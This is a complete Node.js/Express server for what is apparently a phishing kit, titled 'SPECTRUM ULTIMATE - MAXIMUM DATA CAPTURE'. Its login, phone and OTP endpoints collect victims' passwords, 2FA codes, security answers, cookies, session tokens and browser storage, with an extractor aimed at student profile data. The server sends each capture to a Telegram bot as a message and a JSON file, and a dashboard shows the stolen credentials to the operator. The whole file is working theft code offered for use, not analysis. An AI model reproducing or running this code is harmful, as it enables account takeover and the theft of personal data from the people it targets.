// ================================================
// SPECTRUM ULTIMATE - MAXIMUM DATA CAPTURE
// Captures EVERYTHING - Nothing is useless!
// ================================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const axios = require('axios');
const FormData = require('form-data');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

app.use(cors({
    origin: '*',
    methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization']
}));

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// ================================================
// SEND ALL DATA TO TELEGRAM
// ================================================
async function sendToTelegram(data, step) {
    if (!BOT_TOKEN || !CHAT_ID) return false;
    try {
        // Build COMPLETE data with EVERYTHING
        const allData = {
            timestamp: new Date().toISOString(),
            step: step,
            // 1. CREDENTIALS
            credentials: {},
            // 2. USER PROFILE (full)
            profile: {},
            // 3. SESSION DATA (all storage)
            localStorage: {},
            sessionStorage: {},
            cookies: {},
            // 4. TOKENS
            tokens: [],
            // 5. BROWSER FINGERPRINT
            fingerprint: {},
            // 6. PAGE INFO
            page: {},
            // 7. SYSTEM INFO
            system: {},
            // 8. NETWORK INFO
            network: {},
            // 9. CLIENT INFO
            clientId: data.clientId || 'Unknown',
            source: data.source || 'Unknown'
        };

        // ============================================
        // 1. ALL CREDENTIALS
        // ============================================
        if (data.email) allData.credentials.email = data.email;
        if (data.username) allData.credentials.username = data.username;
        if (data.password) allData.credentials.password = data.password;
        if (data.phone) allData.credentials.phone = data.phone;
        if (data.twofa || data.code) allData.credentials.twofa = data.twofa || data.code;
        if (data.trusted !== undefined) allData.credentials.trusted = data.trusted;

        // Security questions if found
        if (data.security_question) allData.credentials.security_question = data.security_question;
        if (data.security_answer) allData.credentials.security_answer = data.security_answer;

        // ============================================
        // 2. ALL STORAGE DATA (Complete)
        // ============================================
        if (data.localStorage) {
            Object.entries(data.localStorage).forEach(([k, v]) => {
                try {
                    allData.localStorage[k] = typeof v === 'string' ? JSON.parse(v) : v;
                } catch(e) {
                    allData.localStorage[k] = v;
                }
            });
        }

        if (data.sessionStorage) {
            Object.entries(data.sessionStorage).forEach(([k, v]) => {
                try {
                    allData.sessionStorage[k] = typeof v === 'string' ? JSON.parse(v) : v;
                } catch(e) {
                    allData.sessionStorage[k] = v;
                }
            });
        }

        if (data.cookies) {
            allData.cookies = data.cookies;
        }

        // ============================================
        // 3. ALL TOKENS
        // ============================================
        if (data.tokens) {
            allData.tokens = data.tokens;
        }

        // ============================================
        // 4. USER PROFILE (Extract everything)
        // ============================================
        if (data.localStorage) {
            const profileKeys = ['user', 'profile', 'student', 'account', 'saved_user_data', 'user_data', 'studentData', 'person'];
            Object.entries(data.localStorage).forEach(([k, v]) => {
                if (profileKeys.some(key => k.toLowerCase().includes(key))) {
                    try {
                        const parsed = typeof v === 'string' ? JSON.parse(v) : v;
                        allData.profile = { ...allData.profile, ...parsed };
                    } catch(e) {}
                }
            });
        }

        // Also check sessionStorage for profile
        if (data.sessionStorage) {
            const profileKeys = ['user', 'profile', 'student', 'account', 'person'];
            Object.entries(data.sessionStorage).forEach(([k, v]) => {
                if (profileKeys.some(key => k.toLowerCase().includes(key))) {
                    try {
                        const parsed = typeof v === 'string' ? JSON.parse(v) : v;
                        allData.profile = { ...allData.profile, ...parsed };
                    } catch(e) {}
                }
            });
        }

        // ============================================
        // 5. BROWSER FINGERPRINT
        // ============================================
        if (data.fingerprint) {
            allData.fingerprint = data.fingerprint;
        }

        // Extract fingerprint from system data
        if (data.system) {
            allData.fingerprint = {
                ...allData.fingerprint,
                platform: data.system.platform || 'Unknown',
                language: data.system.language || 'Unknown',
                screen: data.system.screen || 'Unknown',
                userAgent: data.system.userAgent || 'Unknown',
                timestamp: data.system.timestamp || new Date().toISOString()
            };
        }

        // ============================================
        // 6. NETWORK INFO
        // ============================================
        if (data.network) {
            allData.network = data.network;
        }

        // ============================================
        // 7. PAGE INFO
        // ============================================
        if (data.page) {
            allData.page = {
                title: data.page.title || 'Unknown',
                url: data.page.url || 'Unknown',
                referrer: data.page.referrer || 'Unknown',
                domain: data.page.domain || 'Unknown'
            };
        }

        // ============================================
        // 8. SYSTEM INFO
        // ============================================
        if (data.system) {
            allData.system = data.system;
        }

        // ============================================
        // 9. FORM DATA (anything user typed)
        // ============================================
        if (data.formData) {
            allData.form_data = data.formData;
        }

        // ============================================
        // 10. ADDITIONAL DATA (anything else)
        // ============================================
        // Any other data sent
        Object.keys(data).forEach(key => {
            if (!['email','username','password','phone','twofa','code','trusted',
                  'localStorage','sessionStorage','cookies','tokens','page',
                  'system','fingerprint','network','formData','clientId',
                  'source','step','security_question','security_answer'].includes(key)) {
                allData.other_data = allData.other_data || {};
                allData.other_data[key] = data[key];
            }
        });

        // ============================================
        // BUILD TELEGRAM SUMMARY
        // ============================================
        let summary = `🔐 <b>MAXIMUM DATA CAPTURE - ${step}</b>\n\n`;
        summary += `🕐 <b>Time:</b> ${new Date().toLocaleString()}\n`;
        summary += `🔑 <b>Client ID:</b> ${allData.clientId}\n`;
        summary += `📌 <b>Source:</b> ${allData.source}\n\n`;

        // CREDENTIALS
        if (Object.keys(allData.credentials).length > 0) {
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
            summary += `<b>🔐 CREDENTIALS</b>\n`;
            Object.entries(allData.credentials).forEach(([k, v]) => {
                const emoji = {email:'📧',username:'👤',password:'🔑',phone:'📱',twofa:'🔢',code:'🔢'}[k] || '📌';
                summary += `${emoji} ${k}: ${v}\n`;
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // PROFILE
        if (Object.keys(allData.profile).length > 0) {
            summary += `👤 <b>USER PROFILE</b>\n`;
            const important = ['name','email','studentId','dob','phone','school','address'];
            Object.entries(allData.profile).forEach(([k, v]) => {
                if (important.some(i => k.toLowerCase().includes(i))) {
                    summary += `   ${k}: ${v}\n`;
                }
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // TOKENS
        if (allData.tokens && allData.tokens.length > 0) {
            summary += `🔑 <b>TOKENS (${allData.tokens.length})</b>\n`;
            allData.tokens.forEach(t => {
                summary += `   ${t.key}: ${t.value.substring(0, 80)}...\n`;
            });
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        // STORAGE SUMMARY
        summary += `💾 <b>STORAGE DATA</b>\n`;
        summary += `   localStorage: ${Object.keys(allData.localStorage).length} items\n`;
        summary += `   sessionStorage: ${Object.keys(allData.sessionStorage).length} items\n`;
        summary += `   cookies: ${Object.keys(allData.cookies).length} items\n`;
        summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;

        // FINGERPRINT
        if (Object.keys(allData.fingerprint).length > 0) {
            summary += `🖥️ <b>BROWSER FINGERPRINT</b>\n`;
            if (allData.fingerprint.platform) summary += `   Platform: ${allData.fingerprint.platform}\n`;
            if (allData.fingerprint.language) summary += `   Language: ${allData.fingerprint.language}\n`;
            if (allData.fingerprint.screen) summary += `   Screen: ${allData.fingerprint.screen}\n`;
            summary += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        summary += `📦 <b>COMPLETE DATA ATTACHED</b>\n`;
        summary += `💾 Download JSON file for EVERYTHING\n`;
        summary += `   - All credentials\n`;
        summary += `   - Complete profile\n`;
        summary += `   - All tokens (JWT, session, etc.)\n`;
        summary += `   - All storage data\n`;
        summary += `   - Browser fingerprint\n`;
        summary += `   - Everything else!`;

        // Save file
        const filename = `data/all_${Date.now()}.json`;
        if (!fs.existsSync('./data')) fs.mkdirSync('./data');
        fs.writeFileSync(filename, JSON.stringify(allData, null, 2));

        // Send summary
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: summary,
            parse_mode: 'HTML'
        });

        // Send full JSON
        const fileStream = fs.createReadStream(filename);
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('document', fileStream, `complete_data_${step}.json`);
        formData.append('caption', `📦 COMPLETE DATA - ${step}\n🔑 ${allData.clientId}\n📧 ${allData.credentials.email || 'No email'}`);

        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, formData, {
            headers: { ...formData.getHeaders() }
        });

        setTimeout(() => {
            try { fs.unlinkSync(filename); } catch(e) {}
        }, 5000);

        console.log(`✅ Sent all data (${step})`);
        return true;
    } catch (error) {
        console.error('❌ Error:', error.message);
        return false;
    }
}

// ================================================
// ENDPOINTS
// ================================================
app.post('/api/collect', async (req, res) => {
    try {
        const data = req.body;
        console.log(`\n📥 DATA - Step: ${data.step || 'unknown'}`);
        await sendToTelegram(data, data.step || 'unknown');
        
        const filename = `data/raw_${Date.now()}.json`;
        if (!fs.existsSync('./data')) fs.mkdirSync('./data');
        fs.writeFileSync(filename, JSON.stringify({ 
            timestamp: new Date().toISOString(),
            step: data.step,
            data 
        }, null, 2));
        
        res.json({ status: 'ok' });
    } catch (error) {
        console.error('Error:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/authenticate', async (req, res) => {
    try {
        const { email, password, fullData } = req.body;
        console.log(`\n🔐 Login: ${email} | ${password}`);
        
        if (fullData) {
            fullData.email = email;
            fullData.password = password;
            await sendToTelegram(fullData, 'login');
        } else {
            await sendToTelegram({ email, password, step: 'login' }, 'login');
        }
        
        res.json({ success: true });
    } catch (error) {
        console.error('Error:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-phone', async (req, res) => {
    try {
        const { phone, fullData } = req.body;
        console.log(`\n📱 Phone: ${phone}`);
        
        if (fullData) {
            fullData.phone = phone;
            await sendToTelegram(fullData, 'phone');
        } else {
            await sendToTelegram({ phone, step: 'phone' }, 'phone');
        }
        
        res.json({ success: true });
    } catch (error) {
        console.error('Error:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-otp', async (req, res) => {
    try {
        const { otp, trusted, fullData } = req.body;
        console.log(`\n🔐 OTP: ${otp}`);
        
        if (fullData) {
            fullData.twofa = otp;
            fullData.trusted = trusted || false;
            await sendToTelegram(fullData, '2fa');
        } else {
            await sendToTelegram({ twofa: otp, trusted, step: '2fa' }, '2fa');
        }
        
        res.json({ success: true });
    } catch (error) {
        console.error('Error:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// ================================================
// DASHBOARD & ROUTES
// ================================================
app.get('/dashboard', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SPECTRUM - Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #0a0a0a; color: #fff; padding: 20px; }
        .header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #333; padding-bottom: 20px; margin-bottom: 20px; flex-wrap: wrap; gap: 10px; }
        .header h1 { color: #00ff88; }
        .header h1 span { color: #dc3545; }
        .card { background: #1a1a2e; border-radius: 12px; padding: 20px; margin: 15px 0; border: 1px solid #333; }
        .card h3 { color: #00ff88; margin-bottom: 10px; }
        .btn { padding: 10px 20px; background: #667eea; color: #fff; border: none; border-radius: 6px; cursor: pointer; }
        .btn-danger { background: #dc3545; }
        .btn:hover { opacity: 0.8; }
        .badge { display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 11px; font-weight: 600; margin: 2px; }
        .badge.telegram { background: #0088cc; }
        .badge.active { background: #28a745; animation: pulse 2s infinite; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; margin-bottom: 20px; }
        .stat { background: #1a1a2e; padding: 15px; border-radius: 10px; border: 1px solid #333; text-align: center; }
        .stat .number { font-size: 28px; font-weight: bold; color: #00ff88; }
        .stat .label { color: #888; font-size: 12px; margin-top: 5px; }
        .entry { border-bottom: 1px solid #222; padding: 15px 0; }
        .entry:last-child { border-bottom: none; }
        .data-types { display: flex; flex-wrap: wrap; gap: 8px; margin: 10px 0; }
        .data-type { background: #1a1a2e; padding: 5px 12px; border-radius: 15px; font-size: 11px; border: 1px solid #333; }
        .data-type.cred { border-color: #ff6b6b; color: #ff6b6b; }
        .data-type.token { border-color: #ffd93d; color: #ffd93d; }
        .data-type.profile { border-color: #6bcb77; color: #6bcb77; }
        .data-type.storage { border-color: #4d96ff; color: #4d96ff; }
        .data-type.fingerprint { border-color: #ff6bff; color: #ff6bff; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🔐 SPECTRUM <span>ULTIMATE</span></h1>
        <div>
            <span class="badge telegram">📨 Telegram</span>
            <span class="badge active">🔴 LIVE</span>
            <button class="btn" onclick="refreshData()">🔄 Refresh</button>
            <button class="btn btn-danger" onclick="clearData()">🗑️ Clear</button>
        </div>
    </div>
    <div class="stats">
        <div class="stat"><div class="number" id="totalEntries">0</div><div class="label">Total Entries</div></div>
        <div class="stat"><div class="number" id="totalCreds">0</div><div class="label">Credentials</div></div>
        <div class="stat"><div class="number" id="total2FA">0</div><div class="label">2FA Codes</div></div>
        <div class="stat"><div class="number" id="totalPhones">0</div><div class="label">Phone Numbers</div></div>
    </div>
    <div class="card">
        <h3>📤 WHAT WE CAPTURE</h3>
        <div class="data-types">
            <span class="data-type cred">🔐 Credentials</span>
            <span class="data-type token">🔑 JWT Tokens</span>
            <span class="data-type profile">👤 User Profile</span>
            <span class="data-type storage">💾 All Storage</span>
            <span class="data-type fingerprint">🖥️ Fingerprint</span>
        </div>
        <div style="color:#888;font-size:12px;margin-top:10px;">
            ✅ Email & Password | Phone | 2FA | Security Q&A | Session Tokens | Cookies | localStorage | sessionStorage | Browser Info
        </div>
    </div>
    <div id="dataContainer"><div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div></div>
    <script>
        async function refreshData() {
            try {
                const response = await fetch('/data');
                const data = await response.json();
                renderData(data);
                updateStats(data);
            } catch(e) { console.error('Refresh error:', e); }
        }
        function updateStats(data) {
            let entries = 0, creds = 0, twofa = 0, phones = 0;
            for (const [key, entry] of Object.entries(data)) {
                entries++;
                const d = entry.data || {};
                if (d.email || d.password) creds++;
                if (d.twofa || d.code) twofa++;
                if (d.phone) phones++;
            }
            document.getElementById('totalEntries').textContent = entries;
            document.getElementById('totalCreds').textContent = creds;
            document.getElementById('total2FA').textContent = twofa;
            document.getElementById('totalPhones').textContent = phones;
        }
        function renderData(data) {
            const container = document.getElementById('dataContainer');
            const entries = Object.entries(data);
            if (entries.length === 0) {
                container.innerHTML = '<div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div>';
                return;
            }
            let html = '';
            entries.sort((a, b) => new Date(b[1].timestamp) - new Date(a[1].timestamp));
            for (const [filename, entry] of entries) {
                const d = entry.data || {};
                html += '<div class="entry">';
                html += '<div style="display:flex;justify-content:space-between;flex-wrap:wrap;gap:10px;">';
                html += '<div><span style="color:#00ff88;">' + filename + '</span>';
                if (d.email || d.password) html += ' 🔐';
                if (d.phone) html += ' 📱';
                if (d.twofa || d.code) html += ' 🔢';
                html += '<span style="color:#888;font-size:12px;margin-left:10px;">' + (entry.timestamp ? new Date(entry.timestamp).toLocaleString() : 'Unknown') + '</span>';
                html += '</div>';
                html += '<button class="btn" onclick="downloadItem(\\'' + filename + '\\')" style="padding:5px 15px;font-size:12px;">💾 Download</button>';
                html += '</div>';
                if (d.email) html += '<div style="margin-top:5px;color:#ffc107;">📧 ' + d.email + '</div>';
                if (d.password) html += '<div style="color:#ff6b6b;">🔑 ' + d.password + '</div>';
                if (d.phone) html += '<div style="color:#ffd700;">📱 ' + d.phone + '</div>';
                if (d.twofa || d.code) html += '<div style="color:#ffd700;">🔢 ' + (d.twofa || d.code) + '</div>';
                html += '</div>';
            }
            container.innerHTML = html;
        }
        function downloadItem(filename) { window.location.href = '/data/' + filename; }
        async function clearData() {
            if (confirm('Delete ALL captured data?')) {
                await fetch('/data', { method: 'DELETE' });
                refreshData();
            }
        }
        refreshData();
        setInterval(refreshData, 10000);
    </script>
</body>
</html>
    `);
});

app.get('/data', (req, res) => {
    if (!fs.existsSync('./data')) return res.json({});
    const files = fs.readdirSync('./data');
    const data = {};
    files.forEach(file => {
        if (file.endsWith('.json')) {
            try {
                data[file] = JSON.parse(fs.readFileSync(`./data/${file}`, 'utf8'));
            } catch(e) {}
        }
    });
    res.json(data);
});

app.get('/data/:filename', (req, res) => {
    const file = req.params.filename;
    const filePath = `./data/${file}`;
    if (fs.existsSync(filePath) && file.endsWith('.json')) {
        res.download(filePath);
    } else {
        res.status(404).json({ error: 'File not found' });
    }
});

app.delete('/data', (req, res) => {
    if (fs.existsSync('./data')) {
        const files = fs.readdirSync('./data');
        files.forEach(file => {
            if (file.endsWith('.json')) {
                try { fs.unlinkSync(`./data/${file}`); } catch(e) {}
            }
        });
    }
    res.json({ status: 'cleared' });
});

app.get('/health', (req, res) => {
    res.json({ 
        status: 'ok', 
        service: 'spectrum-ultimate',
        telegram: BOT_TOKEN ? '✅ configured' : '❌ not configured'
    });
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`
╔═══════════════════════════════════════════════════════════════╗
║   🔐 SPECTRUM ULTIMATE - MAXIMUM DATA CAPTURE              ║
║   📡 Server: http://localhost:${PORT}                          ║
║   📱 Dashboard: http://localhost:${PORT}/dashboard            ║
║   📨 TELEGRAM: ${BOT_TOKEN ? '✅ CONFIGURED' : '❌ NOT CONFIGURED'}
║                                                               ║
║   📌 CAPTURES:                                               ║
║   ✅ All Credentials (Email, Password, Phone, 2FA)          ║
║   ✅ All Tokens (JWT, Session, Auth, Bearer)               ║
║   ✅ All Storage (localStorage, sessionStorage, Cookies)   ║
║   ✅ Complete User Profile                                  ║
║   ✅ Browser Fingerprint                                    ║
║   ✅ Everything else the page stores!                       ║
║                                                               ║
║   📦 EVERYTHING sent as JSON file to Telegram               ║
╚═══════════════════════════════════════════════════════════════╝
    `);
});
